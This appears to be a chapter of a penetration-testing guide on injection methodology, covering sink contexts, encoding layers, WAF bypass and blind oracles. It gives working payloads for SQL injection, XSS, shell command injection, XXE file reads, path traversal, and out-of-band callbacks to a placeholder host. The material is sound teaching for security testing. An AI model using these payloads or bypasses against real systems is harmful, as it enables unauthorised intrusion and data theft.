# 02 — The Injection Primer: Parsers, Contexts, Encodings

> **Read this once end-to-end, then return to it whenever a payload "should work" but does not.** Almost every failed exploit is a context or encoding mistake, not a missing payload.

---

## 1. The only model you need

```
SOURCE ──► TRANSFORM ──► SINK
(user input)   (decode, validate,        (SQL, HTML, JS, shell,
                normalize, escape)        template, XML, path, LDAP)
```

Injection happens when **data crosses into an interpreter and the interpreter treats it as syntax**. The exploit is not "a magic string"; it is a string that is syntactically valid **in the exact grammar at the sink**, after every transformation the application applies.

For every input, answer these six questions:

1. **Source** — where does the value enter? (query, body, JSON, header, cookie, path, filename, GraphQL variable)
2. **Transform** — what happens before the sink? (URL decode, HTML encode, trim, lowercase, regex replace, JSON parse, base64 decode, ORM cast)
3. **Sink** — which interpreter consumes it? (database, browser, shell, template engine, XML parser, filesystem, LDAP, XPath, deserializer)
4. **Context** — where inside the grammar does it land? (string literal, numeric literal, identifier, HTML text, attribute, JS string, shell argument)
5. **Boundary** — what privilege or trust level does the sink have? (DB user, OS user, browser origin, tenant)
6. **Proof** — what is the smallest observable difference that proves execution? (error, boolean, time, callback, reflected markup)

If you cannot answer 1–4, you are guessing. Guessing produces false positives and wasted hours.

---

## 2. Context taxonomy

The same character is dangerous or harmless depending on context. `'` breaks a SQL string, does nothing in HTML text, and is a valid character in a shell argument. `<` starts a tag in HTML, is a comparison operator in SQL, and a redirection in shell.

### 2.1 SQL

| Context | Example query fragment | Breakout idea |
|---|---|---|
| String literal | `WHERE name = '$q'` | `'` then comment (`-- -`, `#`, `/*`) |
| Numeric literal | `WHERE id = $id` | No quote needed: `1 OR 1=1` |
| `LIKE` pattern | `WHERE name LIKE '%$q%'` | `%' OR 1=1-- -` |
| `IN` list | `WHERE id IN ($ids)` | `1) OR 1=1-- -` |
| Identifier | `ORDER BY $col` | Cannot quote; use boolean/`CASE`/subquery or allowed column names |
| `LIMIT`/`OFFSET` | `LIMIT $n` | Integers only; stacked/`UNION` may need another vector |
| `INSERT`/`UPDATE` values | `VALUES ('$a','$b')` | Break out of the value; subqueries; error-based |
| JSON path/filter | `JSON_EXTRACT(doc,'$.$key')` | Close the path string; inject SQL after it |

### 2.2 HTML and browser

| Context | Example | Breakout idea |
|---|---|---|
| HTML text | `<p>$q</p>` | `<img src=x onerror=alert(1)>` |
| Attribute (double quote) | `<input value="$q">` | `" onfocus="alert(1)" autofocus="` |
| Attribute (single quote) | `<a title='$q'>` | `' onmouseover='alert(1)` |
| Unquoted attribute | `<input value=$q>` | `x onfocus=alert(1) autofocus` |
| URL attribute | `<a href="$q">` | `javascript:alert(1)` (scheme allowlist bypasses vary) |
| `<script>` block | `<script>var x='$q';</script>` | `';alert(1)//` or `</script><script>alert(1)</script>` |
| JS template literal | `` var x=`$q`; `` | `` ${alert(1)} `` or `` `;alert(1)// `` |
| JS regex | `new RegExp('$q')` | `');alert(1);//` or regex metacharacters |
| HTML comment | `<!-- $q -->` | `--><script>alert(1)</script><!--` |
| CSS context | `style="color:$q"` | `red;background:url(javascript:...)` (legacy) / `expression()` (old IE) |
| DOM sink | `el.innerHTML = $q` | HTML payload; check Trusted Types/CSP |

### 2.3 Shell

| Context | Example | Breakout idea |
|---|---|---|
| Command argument | `ping -c 1 $ip` | `127.0.0.1; id`, `| id`, `&& id`, `$(id)`, `` `id` ``, newline |
| Quoted argument | `sh -c "echo $q"` | Close quote, `$()`, backticks, `\n` |
| Filename argument | `convert $file out.png` | `; id`, `| id`, `$(id)`, argument injection (`--output=...`) |
| `eval`/`system` string | `system("ls $dir")` | Shell metacharacters; newline; `$IFS` for spaces |

### 2.4 Other interpreters

| Interpreter | Minimal probe | Notes |
|---|---|---|
| LDAP filter | `*)(uid=*))(|(uid=*` | Auth bypass and directory dumping |
| XPath | `' or '1'='1` | Node selection, boolean extraction |
| XML | `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]>` | XXE, SSRF, billion laughs (DoS — avoid) |
| Template | `{{7*7}}`, `${7*7}`, `<%= 7*7 %>`, `#{7*7}` | Engine fingerprint first |
| Path | `../../etc/passwd`, `..%2f..%2f`, `....//` | Normalization and root behavior matter |
| Header | `%0d%0aX-Test: 1` | CRLF; response splitting, log injection |
| Deserializer | language-specific magic bytes | See [12-deserialization.md](../vulns/12-deserialization.md) |
| GraphQL | `{__typename}` | Introspection and resolver abuse |

---

## 3. Encoding layers

Encoding is not a security control. It is a **transformation between you and the sink**. You need to know how many times each layer decodes, and in what order.

| Layer | Example | Where it is decoded | Common mistakes |
|---|---|---|---|
| URL / percent | `%27` = `'`, `%2527` = `%27` after one decode | Web server, framework, proxy, app | Double decoding; proxy vs app mismatch |
| HTML entities | `&lt;`, `&#x27;`, `&#39;` | Browser HTML parser | Encoding for HTML then inserting into JS |
| JS escapes | `\x27`, `\u0027`, `\u{27}` | JS engine | JSON parser accepts `\u0027`; HTML does not |
| Unicode | `＜` (U+FF1C), `＇` (U+FF07), Kelvin `K` (U+212A) | Normalization (NFKC/NFKD) | App normalizes after validation |
| Base64 | `J3w...` | Application code | Not a WAF bypass by itself; app must decode it |
| Hex | `0x27`, `%27` | SQL/DB or app | DB-specific literal syntax |
| Charset | `charset=ibm037`, UTF-7 | Server/browser | Content-Type and meta charset confusion |
| Case/whitespace | `SeLeCt`, `/**/`, `%09`, `%0a` | Parser | Denylist is case-sensitive; SQL allows comments as spaces |
| Path | `..%2f`, `%2e%2e/`, `..\`, `....//` | Web server, OS, app | Decode order; Windows separators; normalization |
| Double encoding | `%252e%252e%252f` | Two decode passes | Only useful if two layers decode |

### 3.1 Decode-order thinking

A payload must be valid **after** the last decode and **before** the interpreter parses it. Example: an app URL-decodes a parameter, then puts it into a SQL string, then a WAF inspects the raw request.

- WAF sees `%27` (not a quote) → may allow.
- App decodes to `'` → SQL breaks out.

This is a **parser differential**, and it is the basis of most WAF bypasses. The same idea applies to:

- proxy vs backend (request smuggling, `Content-Length`/`Transfer-Encoding`),
- browser vs server (HTML/JS context, charset),
- app validator vs DB parser (SQL comments, numeric coercion),
- path normalizer vs filesystem (`..;/`, encoded slashes),
- JSON parser vs application (duplicate keys, unicode escapes).

### 3.2 Canonicalization bugs

Validation on one representation, use of another:

- validate `filename` then use a decoded path;
- check `url` starts with `https://` then follow a redirect to `http://169.254.169.254`;
- block `<script>` then browser decodes `&lt;script&gt;` in an attribute;
- strip `../` once, input contains `....//` → after removal becomes `../`;
- lowercase before comparison, but DB collation is case-insensitive in a different way.

Always test with a **negative control**: a value that should be rejected and a value that should be accepted. If both behave the same, your oracle is broken.

---

## 4. Breakout methodology

### Step 1 — Find the delimiters

Send a value containing a spectrum of metacharacters and observe which ones change the response, error, or timing:

```text
' " ` ) ; -- # /* */ %00 < > & | $ { } [ ] \ / : , =
```

Use one character at a time, and compare against a baseline. Do not send a giant "polyglot" first; it hides which character mattered.

### Step 2 — Balance the grammar

For a SQL string `'$q'`:

```
input: '        → query becomes ... = ''' ... → syntax error
input: ''       → ... = '''' ... → valid empty-ish string (no error)
input: '-- -    → ... = ''-- -' ... → comment closes the rest
input: ' OR 1=1-- -
```

For an HTML attribute `value="$q"`:

```
input: " onfocus="alert(1)" autofocus="
result: value="" onfocus="alert(1)" autofocus="""
```

### Step 3 — Comment out the remainder

Every grammar has a comment or terminator:

| Context | Terminators |
|---|---|
| SQL | `-- ` (space required in MySQL), `#` (MySQL), `/* */`, `;` (stacked, DB-dependent) |
| HTML | `-->` inside comments; closing tags |
| JS | `//`, `/* */`, newline (for line comments) |
| Shell | `#` at start of word, newline, `;` |
| XML | `-->`, `]]>` |
| Template | engine-specific (`{# #}`, `{{! }}`, `<%# %>`) |

### Step 4 — Respect the remaining syntax

If the query is `SELECT * FROM t WHERE id = '$q' AND active=1`, your payload must leave `AND active=1` syntactically valid or comment it out. If commenting is blocked, use a boolean expression that absorbs it:

```
' OR 1=1 OR 'a'='a
```

### Step 5 — Confirm with a second, independent payload

A single 500 error is not proof. Confirm with:

- a boolean pair (true vs false),
- a time delay that repeats,
- an OOB callback,
- a reflected marker in the correct context.

---

## 5. Filter and WAF bypass thinking

There are only a few reasons a filter fails:

1. **It is a denylist and missed a synonym.** `SELECT` blocked, `UNION` not; `SLEEP` blocked, `BENCHMARK` not; `script` blocked, `img onerror` not.
2. **It validates a different representation.** Case, encoding, comments, Unicode, double encoding.
3. **It removes a substring once.** `selselectect` → `select` after one removal; nested payloads.
4. **It truncates.** Length limit cuts the payload before the dangerous part; null byte truncation in old stacks.
5. **It inspects a different parser.** WAF vs app, proxy vs backend, browser vs server.
6. **It allows an equivalent syntax.** `OR` vs `||`, `=` vs `LIKE`, `SUBSTRING` vs `MID`, `LIMIT` vs `TOP`.
7. **It only checks the first occurrence.** Duplicate parameters, duplicate JSON keys, header/body conflicts.

### 5.1 The bypass loop

```
blocked? → identify what the filter matches (keyword? char? length? parser?)
        → find a semantic equivalent that does not match
        → verify the backend still interprets it
        → confirm the primitive, not just the bypass
```

Do not collect random payloads from the internet. Characterize the filter with a small set of probes, then construct the minimal bypass.

### 5.2 HTTP-layer bypasses

| Technique | When it helps |
|---|---|
| Parameter pollution (`?id=1&id=2`) | Different components take first/last value |
| JSON duplicate keys (`{"role":"user","role":"admin"}`) | Parser vs validator disagreement |
| Content-Type switching (`json` ↔ `form` ↔ `multipart`) | Validator only parses one format |
| Method override (`X-HTTP-Method-Override`) | Access control checks `POST`, app honors `PUT` |
| Chunked transfer / `CL.TE` | Proxy vs backend request parsing |
| Path normalization (`/admin/..;/`, `%2e`) | Proxy ACL vs backend route |
| Header trust (`X-Forwarded-For`, `X-Original-URL`) | App trusts proxy headers from the client |
| Case/encoding of parameter names | Framework case sensitivity |
| HTTP/2 downgrade | H2 front-end, H1 backend desync |

Details: [bypass/00-waf-filter-bypass.md](../bypass/00-waf-filter-bypass.md), [bypass/01-encoding-and-parsers.md](../bypass/01-encoding-and-parsers.md), [vulns/16-request-smuggling.md](../vulns/16-request-smuggling.md).

---

## 6. Blind oracles

When nothing is reflected, you need an **observable difference**. The four oracles:

### 6.1 Boolean

A true/false condition changes status, length, content, or a downstream effect.

```
' AND 1=1-- -     → baseline-ish
' AND 1=2-- -     → different response
```

Rules:

- Use a **negative control** with the same shape (`' AND 1=3-- -`).
- Compare multiple times; dynamic content can mask the difference.
- Prefer conditions that do not depend on data you have not confirmed (e.g., `LENGTH(database())>0`).

### 6.2 Time

A condition triggers a delay. This is slower but works when output is identical.

```
' AND IF(1=1,SLEEP(3),0)-- -
' AND IF(1=2,SLEEP(3),0)-- -
```

Rules:

- Measure a baseline and several samples; network jitter can be seconds.
- Use a delay large enough to stand out (3–5s) but not so large it looks like DoS.
- Confirm with a second timing function if possible.
- Avoid heavy-query timing on production; it can consume CPU.

### 6.3 Error

Force an error only when the condition is true, and observe the error page/status.

```
' AND 1=CAST((SELECT version()) AS int)-- -   (PostgreSQL)
' AND 1=CONVERT(int,(SELECT @@version))-- -   (MSSQL)
```

Rules:

- Error messages may be suppressed; status code or generic error page may still differ.
- Some DBs return the same error for both branches; test.

### 6.4 Out-of-band (OOB)

The target makes a DNS or HTTP request to a host you control. This is the most reliable oracle when egress is allowed.

```
'; EXEC master..xp_dirtree '\\$COLLAB\a'-- -        (MSSQL, SMB/DNS)
' UNION SELECT LOAD_FILE('\\\\$COLLAB\\a')-- -      (MySQL, Windows UNC)
```

Rules:

- Use unique subdomains per test (`<random>.$COLLAB`) so you know which payload fired.
- DNS is often allowed when HTTP is blocked.
- Do not use OOB against third-party systems; the callback host is yours.

### 6.5 Side channels

Response size, status code, headers, redirect target, timing of a downstream job, cache state, email delivery. Treat them as weak oracles and confirm twice.

---

## 7. Payload engineering workflow

```
1. Map the input and sink (source → transform → sink → context).
2. Baseline + negative control.
3. Minimal context probe (one metacharacter).
4. Confirm the primitive (boolean/time/error/OOB).
5. Characterize the filter (what exactly is blocked?).
6. Build the smallest bypass that preserves semantics.
7. Escalate one step (read → write → execute → pivot).
8. Capture raw evidence and the exact request.
9. Stop at the minimum impact needed to prove the bug.
10. Write the finding and the remediation.
```

### 7.1 A worked example (SQL string)

Target: `GET /product?cat=books` → `SELECT * FROM products WHERE category = 'books'`.

1. `cat=books'` → 500. Baseline `books` → 200. Primitive likely SQL string.
2. `cat=books'-- -` → 200. Comment works; query is MySQL-ish (space after `--`).
3. `cat=books' AND '1'='1'-- -` → 200; `... '1'='2'-- -` → empty/200 different. Boolean oracle.
4. `cat=books' ORDER BY 1-- -` … until error → column count.
5. `cat=books' UNION SELECT 1,2,3-- -` → find displayed columns.
6. `cat=books' UNION SELECT 1,@@version,3-- -` → fingerprint.
7. Extract schema/table/columns; minimal rows.
8. Check file privileges / stacked queries only if needed for impact.
9. Evidence: raw request/response for boolean pair and extraction.

Notice that each step is small, confirmed, and reversible. That is the difference between a finding and a guess.

---

## 8. Common mistakes

- **Encoding for the wrong layer.** HTML-encoding a value that goes into a JS string, or URL-encoding a value the app does not decode.
- **Testing only the happy path.** The vulnerable sink may be in an admin export, a webhook, a PDF generator, or a second-order flow.
- **Ignoring the WAF's parser.** If the WAF normalizes differently than the app, the payload must exploit the difference.
- **Using a polyglot before knowing the context.** It hides which character worked and why.
- **No negative control.** A generic error page looks like "injection" to an untrained eye.
- **Confusing reflection with execution.** A reflected `<` is not XSS until it is in an executable context and the browser parses it.
- **Skipping the second confirmation.** Random timing spikes and cache artifacts create false positives.
- **Escalating too far.** The report needs impact, not a production outage.
- **Forgetting cleanup.** Uploaded shells, test accounts, and modified records must be removed.

---

## 9. Practice drills

1. **Context matrix.** Build a tiny app with five sinks (SQL string, HTML text, attribute, JS string, shell) and make the same input safe/unsafe in each. Write the exact breakout for each.
2. **Encoding ladder.** Take `' OR 1=1-- -` and encode it for URL, HTML, JS, base64, and double-URL. Decode each step manually.
3. **Filter characterization.** Put ModSecurity CRS in front of a lab app. For one payload, find three bypasses using different principles (case, comment, synonym).
4. **Blind oracle statistics.** Measure a 3-second delay 10 times on a lab with background traffic; calculate median and false-positive rate.
5. **Second-order.** Store a payload in a username, then trigger an admin report that uses it in SQL. Explain why input filtering at registration is insufficient.
6. **Parser differential.** Configure a proxy to normalize `%2f` differently from the backend in a lab; exploit the mismatch.

---

## 10. References

- OWASP: Injection Prevention Cheat Sheet, Cross Site Scripting Prevention Cheat Sheet, WSTG
- PortSwigger Web Security Academy: injection, context, and WAF topics
- `PayloadsAllTheThings` — context-specific payload lists (use after understanding)
- SQLMap documentation — tamper scripts and technique flags
- Browser parsing specs: HTML Standard (tokenizer), ECMAScript (string literals), URL Standard
- Database docs: MySQL, PostgreSQL, SQL Server, Oracle, SQLite

**Next:** [Vulnerability index](../README.md#vulnerability-classes--zero-to-advanced) · [01 SQL injection](../vulns/01-sql-injection.md) · [03 XSS](../vulns/03-xss.md)
